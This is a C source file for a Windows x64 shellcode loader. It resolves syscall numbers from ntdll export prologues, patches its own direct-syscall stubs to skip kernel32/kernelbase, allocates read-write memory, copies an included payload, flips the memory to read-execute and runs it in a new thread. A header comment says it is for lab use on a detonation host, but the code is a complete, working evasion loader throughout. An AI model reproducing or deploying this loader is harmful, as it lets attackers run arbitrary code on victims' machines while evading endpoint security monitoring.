/* ===========================================================================
 * loader.c — direct-syscall shellcode loader (x64, Windows)
 * ---------------------------------------------------------------------------
 * Execution path, in order:
 *   1. Resolve SSNs for the five gates we need, patch our own stubs.
 *   2. NtAllocateVirtualMemory(sec=RW)  -> shellcode landing zone
 *   3. copy the payload
 *   4. NtProtectVirtualMemory(sec=RX)   -> flip W^X, no RWX allocation
 *   5. NtCreateThreadEx                 -> execute
 *   6. NtWaitForSingleObject, NtClose
 *
 * Nothing in the execute path goes through kernel32/kernelbase jump stubs.
 * The only ntdll touch is reading export prologues for the SSNs.
 *
 * Lab use only: CADMUS-MARE07 detonation host (wvvm).
 * ======================================================================== */
#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include "hellsgate.h"
#include "payload.h"

/* ---- stubs implemented in syscalls.asm -------------------------------- */
extern NTSTATUS SysNtAllocateVirtualMemory(HANDLE, PVOID *, ULONG_PTR, PSIZE_T, ULONG, ULONG);
extern NTSTATUS SysNtProtectVirtualMemory(HANDLE, PVOID *, PSIZE_T, ULONG, PULONG);
extern NTSTATUS SysNtCreateThreadEx(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
extern NTSTATUS SysNtWaitForSingleObject(HANDLE, BOOLEAN, PLARGE_INTEGER);
extern NTSTATUS SysNtClose(HANDLE);

/* ---- memory constants (winnt.h raw values) ---------------------------- */
#define MEM_COMMIT_RESERVE  0x3000u
#define PAGE_READWRITE_    0x04u
#define PAGE_EXECUTE_READ_ 0x20u
#define THREAD_ALL_ACCESS_ 0x1FFFFFu

/* ---- resolve + patch --------------------------------------------------- */
typedef struct { const char *nt_name; PVOID stub; int ssn; } GATE;

static BOOL resolve_gate(GATE *g)
{
    g->ssn = resolve_ssn(g->nt_name);
    if (g->ssn < 0) {
        printf("[-] %s: SSN not resolved (hooked or missing)\n", g->nt_name);
        return FALSE;
    }
    patch_stub(g->stub, g->ssn);
    printf("[+] %-32s SSN=0x%03X\n", g->nt_name, g->ssn);
    return TRUE;
}

int main(void)
{
    printf("[*] payload: %u bytes\n", (unsigned)PAYLOAD_LEN);

    GATE gates[] = {
        { "NtAllocateVirtualMemory", (PVOID)SysNtAllocateVirtualMemory, 0 },
        { "NtProtectVirtualMemory",  (PVOID)SysNtProtectVirtualMemory,  0 },
        { "NtCreateThreadEx",        (PVOID)SysNtCreateThreadEx,       0 },
        { "NtWaitForSingleObject",   (PVOID)SysNtWaitForSingleObject,  0 },
        { "NtClose",                 (PVOID)SysNtClose,                0 },
    };
    for (size_t i = 0; i < sizeof(gates) / sizeof(gates[0]); i++)
        if (!resolve_gate(&gates[i])) return 1;

    /* 1+2: commit RW, then copy */
    PVOID  base = NULL;
    SIZE_T size = PAYLOAD_LEN;
    NTSTATUS st = SysNtAllocateVirtualMemory((HANDLE)-1, &base, 0, &size,
                                             MEM_COMMIT_RESERVE, PAGE_READWRITE_);
    if (st < 0 || !base) { printf("[-] NtAllocateVirtualMemory: 0x%08lX\n", (unsigned long)st); return 1; }
    printf("[+] RW region @ %p (%zu bytes)\n", base, (size_t)size);

    for (SIZE_T i = 0; i < PAYLOAD_LEN; i++)
        ((PBYTE)base)[i] = payload[i];

    /* 4: flip to RX before execution — no RWX window */
    PVOID  prot_addr = base;
    SIZE_T prot_len  = PAYLOAD_LEN;
    ULONG  old_prot  = 0;
    st = SysNtProtectVirtualMemory((HANDLE)-1, &prot_addr, &prot_len, PAGE_EXECUTE_READ_, &old_prot);
    if (st < 0) { printf("[-] NtProtectVirtualMemory: 0x%08lX\n", (unsigned long)st); return 1; }
    printf("[+] RX region @ %p (old prot 0x%lX)\n", base, (unsigned long)old_prot);

    /* 5: execute in a fresh thread */
    HANDLE hThread = NULL;
    st = SysNtCreateThreadEx(&hThread, THREAD_ALL_ACCESS_, NULL, (HANDLE)-1,
                             base, NULL, 0, 0, 0, 0, NULL);
    if (st < 0 || !hThread) { printf("[-] NtCreateThreadEx: 0x%08lX\n", (unsigned long)st); return 1; }
    printf("[+] thread %p created\n", hThread);

    /* 6: wait, then clean up */
    SysNtWaitForSingleObject(hThread, FALSE, NULL);
    SysNtClose(hThread);
    printf("[+] done\n");
    return 0;
}
